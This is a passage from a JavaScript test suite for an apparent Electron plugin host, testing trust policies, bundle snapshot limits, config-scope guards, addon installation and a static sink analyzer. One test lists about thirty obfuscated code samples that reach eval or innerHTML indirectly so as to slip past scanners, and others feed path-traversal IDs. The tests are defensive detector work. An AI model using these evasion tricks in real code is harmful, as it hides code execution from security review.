        () => snapshotRendererBundleInMemoryAsync(pluginDir, manifest.entry.rendererBundle),
        /ERR_BUNDLE_SYMLINK_ESCAPE/
      );
    } finally {
      fs.promises.lstat = origLstatAsync;
    }
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-39: SDK TS contract v4, strict diagnostic ERR_MANIFEST_FILE_NOT_FOUND, {cause} preservation, pack closeSync cleanup, and trust-policy-port dual-field & unnormalized rejection', async () => {
  // 1. packages/sdk/index.d.ts declares sourceSchemaVersion: 4 matching runtime
  const dts = fs.readFileSync(path.resolve(__dirname, '..', '..', 'packages', 'sdk', 'index.d.ts'), 'utf8');
  assert.match(dts, /readonly\s+sourceSchemaVersion:\s*4\s*;/);

  // 2. test-host mountPluginDir emits strict registered code ERR_MANIFEST_FILE_NOT_FOUND and rethrows non-ENOENT errors
  assert.equal(isStrictDiagnosticCode('ERR_MANIFEST_FILE_NOT_FOUND'), true);
  const tmpDir = makeTempDir('extenra-v600-c39-');
  try {
    const emptyDir = path.join(tmpDir, 'empty-plug');
    fs.mkdirSync(emptyDir, { recursive: true });
    const host = createTestHost({ surface: 'desktop' });
    await assert.rejects(() => host.mountPluginDir(emptyDir), /ERR_MANIFEST_FILE_NOT_FOUND/);

    const origLstat = fs.lstatSync;
    Reflect.set(fs, 'lstatSync', (p, ...rest) => {
      if (String(p).includes('empty-plug') && String(p).endsWith('.json')) {
        const e = new Error('Simulated EACCES');
        e.code = 'EACCES';
        throw e;
      }
      return origLstat.call(fs, p, ...rest);
    });
    try {
      await assert.rejects(() => host.mountPluginDir(emptyDir), /Simulated EACCES/);
    } finally {
      Reflect.set(fs, 'lstatSync', origLstat);
    }

    // 3. esm-cjs-transpiler preserves { cause } on parse error
    try {
      transpileSingleEsmModule('const broken = {;', 'index.mjs', new Set(['index.mjs']), acorn);
      assert.fail('Expected parse-error throw');
    } catch (err) {
      assert.match(err.message, /parse-error/);
      assert.ok(err.cause instanceof Error, 'Expected original parse error in err.cause');
    }

    // 4. pack-runtime-release cleans up .tmp.* file when fs.closeSync throws EIO
    const packOutDir = path.join(tmpDir, 'pack-out');
    fs.mkdirSync(packOutDir, { recursive: true });
    const origOpen = fs.openSync;
    const origClose = fs.closeSync;
    let targetFd = null;
    fs.openSync = (p, ...rest) => {
      const fd = origOpen.call(fs, p, ...rest);
      if (String(p).includes('.tmp.')) targetFd = fd;
      return fd;
    };
    fs.closeSync = (fd) => {
      if (targetFd !== null && fd === targetFd) {
        targetFd = null;
        origClose.call(fs, fd);
        const e = new Error('SIMULATED_EIO_CLOSE');
        e.code = 'EIO';
        throw e;
      }
      return origClose.call(fs, fd);
    };
    try {
      assert.throws(() => packRuntimeRelease({ outDir: packOutDir }), /SIMULATED_EIO_CLOSE/);
    } finally {
      fs.openSync = origOpen;
      fs.closeSync = origClose;
    }
    const leftovers = fs.readdirSync(packOutDir).filter((f) => f.includes('.tmp.'));
    assert.deepEqual(leftovers, [], 'Expected zero leftover .tmp files after closeSync EIO');

    // Also verify writeReleaseFileSafe logs warnings and propagates original error when cleanup closeSync/unlinkSync fail
    const packOutDir2 = path.join(tmpDir, 'pack-out-2');
    fs.mkdirSync(packOutDir2, { recursive: true });
    const origWriteFile = fs.writeFileSync;
    const origUnlink = fs.unlinkSync;
    const origStderrWrite = process.stderr.write;
    const stderrChunks = [];
    let tmpFd2 = null;
    let tmpPath2 = null;
    fs.openSync = (p, ...rest) => {
      const fd = origOpen.call(fs, p, ...rest);
      if (String(p).includes('pack-out-2') && String(p).includes('.tmp.')) {
        tmpFd2 = fd;
        tmpPath2 = p;
      }
      return fd;
    };
    fs.writeFileSync = (target, ...rest) => {
      if (tmpFd2 !== null && target === tmpFd2) {
        const e = new Error('SIMULATED_WRITE_FAIL');
        e.code = 'ENOSPC';
        throw e;
      }
      return origWriteFile.call(fs, target, ...rest);
    };
    fs.closeSync = (fd) => {
      if (tmpFd2 !== null && fd === tmpFd2) {
        tmpFd2 = null;
        origClose.call(fs, fd);
        const e = new Error('SIMULATED_CLEANUP_CLOSE_ERR');
        e.code = 'EIO';
        throw e;
      }
      return origClose.call(fs, fd);
    };
    fs.unlinkSync = (p) => {
      if (tmpPath2 && p === tmpPath2) {
        const e = new Error('SIMULATED_CLEANUP_UNLINK_ERR');
        e.code = 'EACCES';
        throw e;
      }
      return origUnlink.call(fs, p);
    };
    process.stderr.write = (chunk) => {
      stderrChunks.push(String(chunk));
      return true;
    };
    try {
      assert.throws(() => packRuntimeRelease({ outDir: packOutDir2 }), /SIMULATED_WRITE_FAIL/);
    } finally {
      fs.openSync = origOpen;
      fs.writeFileSync = origWriteFile;
      fs.closeSync = origClose;
      fs.unlinkSync = origUnlink;
      process.stderr.write = origStderrWrite;
      if (tmpPath2 && fs.existsSync(tmpPath2)) origUnlink.call(fs, tmpPath2);
    }
    const stderrAll = stderrChunks.join('');
    assert.match(stderrAll, /cleanup closeSync warning/);
    assert.match(stderrAll, /cleanup unlinkSync warning/);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }

  // 5. trust-policy-port fails closed on unnormalized rendererMode:'bundle' with null rendererBundle AND dual-field legacy+v6 pin records
  const sha = 'a'.repeat(64);
  const unnormRes = evaluateTrustDecision(
    { pluginId: 'com.ex.u', trustLevel: 'trusted', rendererMode: 'bundle', entry: { rendererBundle: null }, capabilities: ['renderer'] },
    {},
    { approved: { 'com.ex.u': {} } }
  );
  assert.equal(unnormRes.ok, false);
  assert.equal(unnormRes.reason, 'ERR_TRUST_POLICY_MISSING_RENDERER_PIN');

  const dualFieldRes = evaluateTrustDecision(
    {
      pluginId: 'com.ex.dual',
      trustLevel: 'trusted',
      rendererMode: 'bundle',
      entry: { rendererBundle: { rootDir: 'src', entryFile: 'index.js', format: 'cjs' } },
      capabilities: ['renderer'],
    },
    { rendererBundleSha256: sha },
    { approved: { 'com.ex.dual': { rendererSha256: sha, rendererBundleSha256: sha } } }
  );
  assert.equal(dualFieldRes.ok, false);
  assert.equal(dualFieldRes.reason, 'ERR_TRUST_POLICY_MISSING_RENDERER_PIN');

  const noneMismatch = evaluateTrustDecision(
    { pluginId: 'com.ex.none', trustLevel: 'trusted', rendererMode: 'none', entry: {}, capabilities: ['renderer'] },
    {},
    { approved: { 'com.ex.none': { rendererBundleSha256: sha } } }
  );
  assert.equal(noneMismatch.ok, false);
  assert.equal(noneMismatch.reason, 'ERR_TRUST_POLICY_RENDERER_MODE_MISMATCH');
});

test('TC-V600-40: ag-addon dist swap AggregateError & --from-esm overlap, async config-bridge scope guards, async mainHook snapshot limits, and profile detectOnly contract', async () => {
  const { createConfigBridge } = require('../../src/runtime/main/config-bridge');
  const { snapshotPluginBundleInMemoryAsync } = require('../../src/runtime/main/trust-verifier');
  const { ANTIGRAVITY_HOST_PROFILE } = require('../../src/profiles/antigravity');

  // 1. Profile-injected updateSurvival detectOnly policy
  assert.equal(ANTIGRAVITY_HOST_PROFILE.updateSurvival.resolveDetectOnly('darwin'), true);
  assert.equal(ANTIGRAVITY_HOST_PROFILE.updateSurvival.resolveDetectOnly('win32'), false);
  assert.equal(ANTIGRAVITY_HOST_PROFILE.updateSurvival.resolveDetectOnly('linux'), false);

  const tmpDir = makeTempDir('extenra-v600-c40-');
  try {
    // 2. ag-addon --from-esm overlapping rendererBundle.rootDir or dist fails closed
    const overlapProj = path.join(tmpDir, 'overlap-proj');
    fs.mkdirSync(path.join(overlapProj, 'src'), { recursive: true });
    fs.mkdirSync(path.join(overlapProj, 'dist'), { recursive: true });
    fs.writeFileSync(path.join(overlapProj, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    fs.writeFileSync(path.join(overlapProj, 'addon-manifest.json'), JSON.stringify(createV4Manifest(), null, 2), 'utf8');
    const overlapRes = agAddonCli.cmdBuildOrPack(overlapProj, 'pack', { fromEsm: 'src' });
    assert.equal(overlapRes.ok, false);
    assert.equal(overlapRes.reason, 'ERR_INVALID_CLI_OPTION');
    const overlapDistRes = agAddonCli.cmdBuildOrPack(overlapProj, 'pack', { fromEsm: 'dist' });
    assert.equal(overlapDistRes.ok, false);
    assert.equal(overlapDistRes.reason, 'ERR_INVALID_CLI_OPTION');

    // 3. ag-addon dist swap + rollback dual failure wraps both errors in AggregateError cause; backup cleanup logs warning
    const swapProj = path.join(tmpDir, 'swap-proj');
    fs.mkdirSync(path.join(swapProj, 'src'), { recursive: true });
    fs.mkdirSync(path.join(swapProj, 'dist'), { recursive: true });
    fs.writeFileSync(path.join(swapProj, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    fs.writeFileSync(path.join(swapProj, 'addon-manifest.json'), JSON.stringify(createV4Manifest(), null, 2), 'utf8');

    const origRename = fs.renameSync;
    let renameCalls = 0;
    fs.renameSync = (from, to) => {
      const f = String(from);
      const t = String(to);
      if (f.includes('swap-proj') && (f.endsWith(`${path.sep}dist`) || t.endsWith(`${path.sep}dist`))) {
        renameCalls += 1;
        if (renameCalls === 1) return origRename.call(fs, from, to); // dist -> dist.bak
        if (renameCalls === 2) {
          const e = new Error('SIMULATED_SWAP_FAIL');
          e.code = 'EACCES';
          throw e;
        }
        if (renameCalls === 3) {
          const e = new Error('SIMULATED_ROLLBACK_FAIL');
          e.code = 'EIO';
          throw e;
        }
      }
      return origRename.call(fs, from, to);
    };
    let dualRes = null;
    try {
      dualRes = agAddonCli.cmdBuildOrPack(swapProj, 'pack');
    } finally {
      fs.renameSync = origRename;
    }
    assert.equal(dualRes.ok, false);
    assert.match(dualRes.errors.join(' '), /SIMULATED_SWAP_FAIL/);
    assert.match(dualRes.errors.join(' '), /SIMULATED_ROLLBACK_FAIL/);

    // Backup cleanup non-ENOENT failure warns on stderr without losing successful build
    fs.mkdirSync(path.join(swapProj, 'dist'), { recursive: true });
    const origRm = fs.rmSync;
    const origStderr = process.stderr.write;
    const warnings = [];
    fs.rmSync = (p, opts) => {
      if (String(p).includes('dist.bak-')) {
        const e = new Error('SIMULATED_BAK_RM_ERR');
        e.code = 'EBUSY';
        throw e;
      }
      return origRm.call(fs, p, opts);
    };
    process.stderr.write = (chunk) => {
      warnings.push(String(chunk));
      return true;
    };
    try {
      const okSwap = agAddonCli.cmdBuildOrPack(swapProj, 'pack');
      assert.equal(okSwap.ok, true);
    } finally {
      fs.rmSync = origRm;
      process.stderr.write = origStderr;
    }
    assert.match(warnings.join(''), /backup cleanup warning/);

    // 4. Async config-bridge writeScopeForPluginAsync enforces all scope/access/unsupported/exception boundaries
    const cfgFile = path.join(tmpDir, 'scope.json');
    const roFile = path.join(tmpDir, 'ro.json');
    fs.writeFileSync(cfgFile, '{"a":1}\n', 'utf8');
    fs.writeFileSync(roFile, '{"b":2}\n', 'utf8');
    const bridge = createConfigBridge({
      configScopes: {
        'demo:rw': { kind: 'file', path: cfgFile, access: 'rw', maxBytes: 4096 },
        'demo:ro': { kind: 'file', path: roFile, access: 'ro', maxBytes: 4096 },
      },
    });
    const binding = {
      pluginId: 'com.ex.cfg',
      scopes: [
        { scopeId: 'demo:rw', access: 'rw', maxBytes: 4096 },
        { scopeId: 'demo:ro', access: 'rw', maxBytes: 4096 },
        { scopeId: 'demo:ro-plug', access: 'ro', maxBytes: 4096 },
        { scopeId: 'demo:missing-host', access: 'rw', maxBytes: 4096 },
      ],
    };
    assert.equal((await bridge.writeScopeForPluginAsync('com.ex.cfg', binding, '', '{}')).reason, 'ERR_INVALID_CONFIG_SCOPE_ID');
    assert.equal((await bridge.writeScopeForPluginAsync('com.ex.cfg', binding, 'demo:undeclared', '{}')).reason, 'ERR_CONFIG_SCOPE_NOT_DECLARED');
    assert.equal((await bridge.writeScopeForPluginAsync('com.ex.cfg', binding, 'demo:ro-plug', '{}')).reason, 'ERR_CONFIG_SCOPE_READ_ONLY');
    assert.equal((await bridge.writeScopeForPluginAsync('com.ex.cfg', binding, 'demo:missing-host', '{}')).reason, 'ERR_CONFIG_SCOPE_NOT_SUPPORTED');
    assert.equal((await bridge.writeScopeForPluginAsync('com.ex.cfg', binding, 'demo:ro', '{}')).reason, 'ERR_CONFIG_SCOPE_READ_ONLY');

    // 5. Async mainHook bundle snapshot rejects oversized (>8 MiB) file and escaped realpath
    const mhDir = path.join(tmpDir, 'mh-oversize');
    fs.mkdirSync(mhDir, { recursive: true });
    fs.writeFileSync(path.join(mhDir, 'big.js'), Buffer.alloc(8 * 1024 * 1024 + 64, 0x20));
    await assert.rejects(() => snapshotPluginBundleInMemoryAsync(mhDir), /ERR_BUNDLE_SIZE_LIMIT_EXCEEDED/);

    const mhOkDir = path.join(tmpDir, 'mh-ok');
    fs.mkdirSync(mhOkDir, { recursive: true });
    fs.writeFileSync(path.join(mhOkDir, 'hook.js'), 'module.exports = {};\n', 'utf8');
    const origRealpathAsync = fs.promises.realpath;
    fs.promises.realpath = async (p) => {
      if (String(p).endsWith('hook.js')) return path.join(tmpDir, 'outside.js');
      return origRealpathAsync.call(fs.promises, p);
    };
    try {
      await assert.rejects(() => snapshotPluginBundleInMemoryAsync(mhOkDir), /ERR_BUNDLE_SYMLINK_ESCAPE/);
    } finally {
      fs.promises.realpath = origRealpathAsync;
    }
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-41: js-sink-analyzer blocks string-replace callback $ literal/stateful vectors, __proto__ prototype chains, and non-linear regex unions across single-file and module-graph modes', () => {
  const { scanUnsafeSinksAst } = agAddonCli;
  const singleAndGraphCases = [
    ['replace-$$', "const k = ({ '$$': 'eval', '$': 'safe' })['x'.replace('x', () => '$$')]; globalThis[k]('1');"],
    ['replace-$&', "const k = ({ '$&': 'innerHTML', 'x': 'id' })['x'.replace('x', () => '$&')]; document.body[k] = '<img>';"],
    ['replaceAll-$$', "const k = ({ '$$': 'eval', '$': 'safe' })['x'.replaceAll('x', () => '$$')]; globalThis[k]('1');"],
    ['replace-$\'', `const k = ({ "$'z": 'eval', 'zz': 'safe' })['xz'.replace('x', () => "$'")]; globalThis[k]('1');`],
    ['replace-$`', "const k = ({ 'a$`': 'eval', 'aa': 'safe' })['ax'.replace('x', () => '$`')]; globalThis[k]('1');"],
    ['replace-call-$$', "const k = ({ '$$': 'eval', '$': 'safe' })[String.prototype.replace.call('x','x',()=>'$$')]; globalThis[k]('1');"],
    ['replace-empty-pat', "const k = ({ '$$x': 'eval', '$x': 'safe' })['x'.replace('',()=>'$$')]; globalThis[k]('1');"],
    ['replaceAll-stateful-counter', "let c = 0; const k = ({ 'ab': 'eval', 'aa': 'safe' })['xx'.replaceAll('x', () => (c++ === 0 ? 'a' : 'b'))]; globalThis[k]('1');"],
    ['replaceAll-rest-offset', "const k = ({ 'ab': 'eval', 'aa': 'safe' })['xx'.replaceAll('x', (...a) => a[1] === 0 ? 'a' : 'b')]; globalThis[k]('1');"],
    ['replaceAll-arguments-offset', "const k = ({ 'ab': 'eval', 'aa': 'safe' })['xx'.replaceAll('x', function() { return arguments[1] === 0 ? 'a' : 'b'; })]; globalThis[k]('1');"],
    ['replaceAll-queue-shift', "const q = ['a', 'b']; const k = ({ 'ab': 'eval', 'aa': 'safe' })['xx'.replaceAll('x', () => q.shift())]; globalThis[k]('1');"],
    ['proto-async-desc', 'const k = globalThis.unk; Object.getOwnPropertyDescriptor((async()=>{}).__proto__, k);'],
    ['proto-async-computed', 'const k = globalThis.unk; ((async()=>{}).__proto__)[k];'],
    ['proto-arrow-bracket', "const k = globalThis.unk; (()=>{})['__proto__'][k];"],
    ['proto-reflect-desc', 'const k = globalThis.unk; Reflect.getOwnPropertyDescriptor((async()=>{}).__proto__, k);'],
    ['proto-reflect-get', 'const k = globalThis.unk; Reflect.get((async()=>{}).__proto__, k);'],
    ['proto-dom-body', 'const k = globalThis.unk; Object.getOwnPropertyDescriptor(document.body.__proto__, k);'],
    ['proto-dom-chain2', 'const k = globalThis.unk; document.body.__proto__.__proto__[k];'],
    ['proto-location-static-href', "Object.getOwnPropertyDescriptor(location.__proto__, 'href');"],
    ['proto-location-dyn', 'const k = globalThis.unk; Object.getOwnPropertyDescriptor(location.__proto__, k);'],
    ['proto-anchor-static-href', "Object.getOwnPropertyDescriptor(document.createElement('a').__proto__, 'href');"],
    ['proto-document-dyn', 'const k = globalThis.unk; Object.getOwnPropertyDescriptor(document.__proto__, k);'],
    ['proto-reflect-getter', "const k = globalThis.unk; Object.getOwnPropertyDescriptor(Reflect.get(async()=>{}, '__proto__'), k);"],
    ['regex-union-replace', "const re = Math.random() > 2 ? /NOMATCH/ : /(a+)+$/; const k = ({ 'eval': 'eval', 'aaa': 'safe' })['aaa'.replace(re, 'eval')]; globalThis[k]('1');"],
    ['regex-union-split', "const re = Math.random() > 2 ? /NOMATCH/ : /(a+)+$/; const parts = 'aaa'.split(re); const k = ({ '': 'eval', 'aaa': 'safe' })[parts[0]]; globalThis[k]('1');"],
    ['regex-union-split-call', "const re = Math.random() > 2 ? /NOMATCH/ : /(a+)+$/; const parts = String.prototype.split.call('aaa', re); const k = ({ '': 'eval', 'aaa': 'safe' })[parts[0]]; globalThis[k]('1');"],
    ['regex-invalid-split', "const re = new RegExp('['); const parts = 'aaa'.split(re); const k = ({ 'aaa': 'eval' })[parts[0]]; globalThis[k]('1');"],
    ['regex-invalid-exec', "const re = new RegExp('['); const m = re.exec('aaa'); const k = ({ 'aaa': 'eval', 'none': 'safe' })[m ? m[0] : 'none']; globalThis[k]('1');"],
    ['regex-union-match', "const re = Math.random() > 2 ? /NOMATCH/ : /(a+)+$/; const m = 'aaa'.match(re); const k = ({ 'aaa': 'eval', 'none': 'safe' })[m ? m[0] : 'none']; globalThis[k]('1');"],
    ['regex-union-exec', "const re = Math.random() > 2 ? /NOMATCH/ : /(a+)+$/; const m = re.exec('aaa'); const k = ({ 'aaa': 'eval', 'none': 'safe' })[m ? m[0] : 'none']; globalThis[k]('1');"],
  ];

  for (const [label, code] of singleAndGraphCases) {
    const singleRes = scanUnsafeSinksAst(code);
    assert.equal(singleRes.ok, false, `Single-file scan must block ${label}`);
    assert.ok(singleRes.violations.length > 0, `Single-file violations non-empty for ${label}`);

    const files = new Map([['index.js', { buf: Buffer.from(code, 'utf8'), sha256: '0'.repeat(64) }]]);
    const graphRes = analyzeModuleGraph(files, 'index.js');
    assert.equal(graphRes.ok, false, `Module-graph scan must block ${label}`);
    assert.ok(graphRes.violations.length > 0, `Module-graph violations non-empty for ${label}`);
  }

  const crossModFiles = new Map([
    ['helper.js', { buf: Buffer.from("module.exports = 'x'.replace('x', () => '$$');\n", 'utf8'), sha256: '1'.repeat(64) }],
    ['index.js', { buf: Buffer.from("const s = require('./helper.js'); const k = ({ '$$': 'eval', '$': 'safe' })[s]; globalThis[k]('1');\n", 'utf8'), sha256: '2'.repeat(64) }],
  ]);
  const crossRes = analyzeModuleGraph(crossModFiles, 'index.js');
  assert.equal(crossRes.ok, false, 'Cross-module string replace callback $$ must be blocked');

  const benignRes = scanUnsafeSinksAst("const safeA = 'hello'.replace('h', () => 'H'); const safeB = 'aaa'.replace(/(a+)+$/, 'x'); void [safeA, safeB];");
  assert.equal(benignRes.ok, true);
  assert.deepEqual(benignRes.violations, []);
});

test('TC-V600-42: reconcileElectronHost honors real ctx.activeProfile detectOnly policy without hardcoded darwin branching and enforces single-profile process.platform boundary', () => {
  const { resolveElectronPaths } = require('../../src/adapters/electron/electron-host-lifecycle-port');
  const { reconcileElectronHost } = require('../../src/adapters/electron/update-reconciler');
  const { createUpdateSurvivalHook } = require('../../src/runtime/main/update-survival-hook');
  const { ANTIGRAVITY_HOST_PROFILE } = require('../../src/profiles/antigravity');

  const tmpDir = makeTempDir('extenra-v600-42-');
  try {
    const fakeHome = path.join(tmpDir, 'home');
    const fakeLocal = path.join(tmpDir, 'local');
    const fakeData = path.join(tmpDir, 'data');
    const baseCtx = resolveElectronPaths(
      ANTIGRAVITY_HOST_PROFILE,
      { USERPROFILE: fakeHome, HOME: fakeHome, LOCALAPPDATA: fakeLocal },
      {
        appDir: path.join(tmpDir, 'app'),
        hostDataDir: fakeData,
        RECONCILE_STATE_PATH: path.join(fakeData, 'reconcile-state.json'),
      }
    );
    assert.ok(baseCtx.activeProfile, 'real ctx must expose activeProfile');
    assert.equal(typeof baseCtx.activeProfile.updateSurvival.resolveDetectOnly, 'function');

    const fakeDiag = {
      asarExists: true,
      updatedUnpatched: true,
      status: 'UPDATED_UNPATCHED',
      asarSha256: 'a'.repeat(64),
      appVersion: '6.0.0',
      rolledBackAt: null,
    };

    let installCalls1 = 0;
    const detectOnlyCtx = {
      ...baseCtx,
      activeProfile: {
        ...baseCtx.activeProfile,
        updateSurvival: {
          ...baseCtx.activeProfile.updateSurvival,
          resolveDetectOnly: () => true,
        },
      },
    };
    const res1 = reconcileElectronHost(
      detectOnlyCtx,
      {
        diagnoseHost: () => fakeDiag,
        installHost: () => {
          installCalls1 += 1;
          return { ok: true, reason: 'INSTALLED' };
        },
      },
      { hostVersion: '6.0.0' }
    );
    assert.equal(res1.action, 'SKIPPED');
    assert.equal(res1.reason, 'MACOS_DETECT_ONLY');
    assert.equal(installCalls1, 0);

    let installCalls2 = 0;
    const allowDarwinCtx = {
      ...baseCtx,
      activeProfile: {
        ...baseCtx.activeProfile,
        updateSurvival: {
          ...baseCtx.activeProfile.updateSurvival,
          resolveDetectOnly: () => false,
        },
      },
    };
    const res2 = reconcileElectronHost(
      allowDarwinCtx,
      {
        diagnoseHost: () => fakeDiag,
        installHost: () => {
          installCalls2 += 1;
          return { ok: true, reason: 'INSTALLED' };
        },
      },
      { hostVersion: '6.0.0', platform: 'darwin' }
    );
    assert.equal(res2.action, 'REPATCHED');
    assert.equal(installCalls2, 1);

    let installCalls3 = 0;
    const res3 = reconcileElectronHost(
      baseCtx,
      {
        diagnoseHost: () => fakeDiag,
        installHost: () => {
          installCalls3 += 1;
          return { ok: true, reason: 'INSTALLED' };
        },
      },
      { hostVersion: '6.0.0', platform: 'darwin' }
    );
    assert.equal(res3.action, 'SKIPPED');
    assert.equal(res3.reason, 'MACOS_DETECT_ONLY');
    assert.equal(installCalls3, 0);

    assert.equal(typeof ANTIGRAVITY_HOST_PROFILE.updateSurvival.isEnabledForPlatform, 'function');
    const hookWin = createUpdateSurvivalHook({
      updateSurvival: ANTIGRAVITY_HOST_PROFILE.updateSurvival,
      hostDataDir: path.join(tmpDir, 'data'),
      platform: 'win32',
    });
    assert.equal(hookWin.getStatus().enabledForPlatform, true);
    const hookMac = createUpdateSurvivalHook({
      updateSurvival: ANTIGRAVITY_HOST_PROFILE.updateSurvival,
      hostDataDir: path.join(tmpDir, 'data'),
      platform: 'darwin',
    });
    assert.equal(hookMac.getStatus().enabledForPlatform, false);

    const srcRoot = path.resolve(__dirname, '..', '..', 'src');
    const platformHits = [];
    const walkJs = (dir) => {
      for (const ent of fs.readdirSync(dir, { withFileTypes: true })) {
        const full = path.join(dir, ent.name);
        if (ent.isDirectory()) walkJs(full);
        else if (ent.name.endsWith('.js')) {
          const text = fs.readFileSync(full, 'utf8');
          if (text.includes('process.platform')) {
            platformHits.push(path.relative(srcRoot, full).replace(/\\/g, '/'));
          }
        }
      }
    };
    walkJs(srcRoot);
    assert.deepEqual(platformHits, ['profiles/antigravity.js']);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-43: async Main runtime paths execute with zero fs.*Sync hits, storage-v3 handles null-proto throws safely, and host-admin preserves colon-suffixed diagnostics', async () => {
  const zlib = require('node:zlib');
  const crypto = require('node:crypto');
  const { installAddonFromGitHub } = require('../../src/runtime/main/github-addon-installer');
  const { createUpdateManager } = require('../../src/runtime/main/update-manager');
  const { createDefaultTrustedSourcesPolicy } = require('../../src/runtime/main/trusted-asset-verifier');
  const { createLoopbackPortAllocator } = require('../../src/runtime/main/loopback-port-allocator');
  const { ANTIGRAVITY_HOST_PROFILE } = require('../../src/profiles/antigravity');

  const makeTarEntry = (name, contentBuf) => {
    const header = Buffer.alloc(512, 0);
    header.write(name, 0, Math.min(100, name.length), 'utf8');
    header.write('0000644\0', 100, 8, 'utf8');
    header.write('0000000\0', 108, 8, 'utf8');
    header.write('0000000\0', 116, 8, 'utf8');
    header.write(contentBuf.length.toString(8).padStart(11, '0') + '\0', 124, 12, 'utf8');
    header.write(Math.floor(Date.now() / 1000).toString(8).padStart(11, '0') + '\0', 136, 12, 'utf8');
    header.fill(0x20, 148, 156);
    header.write('0', 156, 1, 'utf8');
    header.write('ustar\0', 257, 6, 'utf8');
    header.write('00', 263, 2, 'utf8');
    let sum = 0;
    for (let i = 0; i < 512; i += 1) sum += header[i];
    header.write(sum.toString(8).padStart(6, '0') + '\0 ', 148, 8, 'utf8');
    const pad = (512 - (contentBuf.length % 512)) % 512;
    return Buffer.concat([header, contentBuf, Buffer.alloc(pad, 0)]);
  };

  const makeAddonTarGz = (pluginId, version, { withMainHook = false } = {}) => {
    const manifest = {
      schemaVersion: 4,
      pluginId,
      displayName: 'Zero Sync Addon',
      version,
      trustLevel: withMainHook ? 'trusted' : 'restricted',
      capabilities: withMainHook ? ['renderer', 'mainHook'] : ['renderer'],
      entry: {
        rendererBundle: { format: 'cjs', rootDir: 'dist', entryFile: 'index.js' },
        ...(withMainHook ? { mainHookScript: 'main/hook.js' } : {}),
      },
      update: { github: 'trusted-owner/zerosync-repo' },
    };
    const entries = [
      makeTarEntry('pkg/addon-manifest.json', Buffer.from(JSON.stringify(manifest, null, 2) + '\n', 'utf8')),
      makeTarEntry('pkg/dist/index.js', Buffer.from('module.exports = { activate() {} };\n', 'utf8')),
    ];
    if (withMainHook) {
      entries.push(makeTarEntry('pkg/main/hook.js', Buffer.from('module.exports = { onLoad() {} };\n', 'utf8')));
    }
    entries.push(Buffer.alloc(1024, 0));
    return zlib.gzipSync(Buffer.concat(entries));
  };

  const tmpDir = makeTempDir('extenra-v600-43-');
  try {
    const addonsDir = path.join(tmpDir, 'addons');
    const pluginsRootDir = path.join(tmpDir, 'plugins');
    const hostDataDir = path.join(tmpDir, 'data');
    fs.mkdirSync(addonsDir, { recursive: true });
    fs.mkdirSync(pluginsRootDir, { recursive: true });
    fs.mkdirSync(hostDataDir, { recursive: true });
    // Corrupt JSON file in addonsDir must be skipped cleanly by readManifestsInDirAsync
    fs.writeFileSync(path.join(addonsDir, 'corrupt-entry.json'), '{broken', 'utf8');

    const policy = { ...createDefaultTrustedSourcesPolicy(), trustedOwners: ['trusted-owner'] };
    const tgz1 = makeAddonTarGz('zerosync-addon', '1.0.0');
    const sha1 = crypto.createHash('sha256').update(tgz1).digest('hex');
    const tgz2 = makeAddonTarGz('zerosync-addon', '1.1.0');
    const sha2 = crypto.createHash('sha256').update(tgz2).digest('hex');
    const tgzMain = makeAddonTarGz('zerosync-main-addon', '1.0.0', { withMainHook: true });
    const shaMain = crypto.createHash('sha256').update(tgzMain).digest('hex');
    let activeTgz = tgz1;
    let activeSha = sha1;
    let activeTag = 'v1.0.0';

    const fetchJson = async () => ({
      ok: true,
      status: 200,
      data: {
        tag_name: activeTag,
        draft: false,
        prerelease: false,
        html_url: `https://github.com/trusted-owner/zerosync-repo/releases/tag/${activeTag}`,
        published_at: '2026-12-15T00:00:00Z',
        assets: [
          { name: `zerosync-repo-${activeTag}.tar.gz`, browser_download_url: `https://release-assets.githubusercontent.com/zerosync-repo-${activeTag}.tar.gz`, digest: `sha256:${activeSha}` },
          { name: 'SHA256SUMS.txt', browser_download_url: 'https://release-assets.githubusercontent.com/SHA256SUMS.txt' },
        ],
      },
    });
    const fetchBuffer = async (url) => {
      if (url.endsWith('SHA256SUMS.txt')) {
        return { ok: true, status: 200, buffer: Buffer.from(`${activeSha}  zerosync-repo-${activeTag}.tar.gz\n`, 'utf8') };
      }
      return { ok: true, status: 200, buffer: activeTgz };
    };

    const instRes = await runWithZeroSyncSpy('installAddonFromGitHub', () =>
      installAddonFromGitHub({
        repoUrl: 'trusted-owner/zerosync-repo',
        addonsDir,
        pluginsRootDir,
        profile: ANTIGRAVITY_HOST_PROFILE,
        trustedSourcesPolicy: policy,
        fetchJson,
        fetchBuffer,
      })
    );
    assert.equal(instRes.ok, true);

    activeTgz = tgzMain;
    activeSha = shaMain;
    activeTag = 'v1.0.1';
    const instMainRes = await runWithZeroSyncSpy('installAddonFromGitHub(mainHook)', () =>
      installAddonFromGitHub({
        repoUrl: 'trusted-owner/zerosync-repo',
        addonsDir,
        pluginsRootDir,
        profile: ANTIGRAVITY_HOST_PROFILE,
        trustedSourcesPolicy: policy,
        fetchJson,
        fetchBuffer,
      })
    );
    assert.equal(instMainRes.ok, true);

    const um = createUpdateManager({
      hostDataDir,
      addonsDir,
      pluginsRootDir,
      profile: ANTIGRAVITY_HOST_PROFILE,
      trustedSourcesPolicy: policy,
      fetchJson,
      fetchBuffer,
      disableScheduler: true,
    });
    activeTgz = tgz2;
    activeSha = sha2;
    activeTag = 'v1.1.0';
    const checkRes = await runWithZeroSyncSpy('checkPluginSelfUpdate', () => um.checkPluginSelfUpdate('zerosync-addon'));
    assert.equal(checkRes.ok, true);
    const applyRes = await runWithZeroSyncSpy('applyPluginUpdate', () => um.applyPluginUpdate('zerosync-addon'));
    assert.equal(applyRes.ok, true);
    const badStatusRes = await um.getPluginSelfUpdateStatusAsync('../bad');
    assert.equal(badStatusRes.ok, false);
    const badRecRes = await um.recordPluginSourceAsync('../bad', {});
    assert.equal(badRecRes.ok, false);
    const badApplyRes = await um.applyPluginUpdate('../bad');
    assert.equal(badApplyRes.ok, false);
    await um.dispose();
    const disposedApplyRes = await um.applyPluginUpdate('zerosync-addon');
    assert.equal(disposedApplyRes.ok, false);
    assert.equal(disposedApplyRes.reason, 'ERR_UPDATE_MANAGER_DISPOSED');
